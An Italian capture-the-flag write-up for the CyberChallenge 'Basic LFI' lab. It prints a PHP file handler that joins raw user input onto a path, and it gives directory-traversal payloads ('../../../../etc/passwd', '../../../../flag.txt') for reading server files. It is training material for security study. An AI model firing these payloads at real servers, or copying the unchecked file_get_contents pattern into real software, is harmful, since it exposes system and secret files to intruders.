# Basic LFI

Effettuare una Local File Inclusion, su http://basiclfi.challs.cyberchallenge.it/. 

Accedendo al sito, si può ispezionare il codice per cercare punti di ingresso. Si può accedere ad i file presenti apponendo ```/static.php?static_file=``` seguito dal nome del file sul server, quindi è possibile inserire un input arbitrario. Inserendo ```../static.php```, è possibile scaricare lo stesso file PHP:
```php
<?php

if(isset($_GET['static_file']) && !is_array($_GET['static_file'])){
    $filename = $_GET['static_file'];

    $content = @file_get_contents('static/' . $filename);
    if($content === FALSE){
        header('HTTP/1.1 404');
        die('');
    }

    $filename_parts = explode('.', $filename);
    $extension = end($filename_parts);
    
    switch($extension){
        case "js":
            header('Content-Type: application/javascript');
            break; 
        case "css":
            header('Content-Type: text/css');
            break;
        case "png":
            header('Content-Type: image/png');
            break;
        default:
            header('Content-Type: binary/octet-stream');
    }

    echo $content;

}
```
Quando carica un file, il suo percorso viene calcolato apponendo l'input dell'utente a ```static```. 

Per capire a che livello si trova la radice del filesystem, si prova ad accedere a file comuni come ```/ect/passwd```, inserendo un numero sempre maggiore di ```../```. La richiesta ha successo con ```../../../../etc/passwd```. 
Si ottiene la flag accedendo al file ```/flag.txt```, quindi con ```../../../../flag.txt```. Si è supposto la flag fosse in questa directory, ma si potrebbe effettuare una ricerca automatizzando la richiesta e cercando su varie directory del filesystem del server. 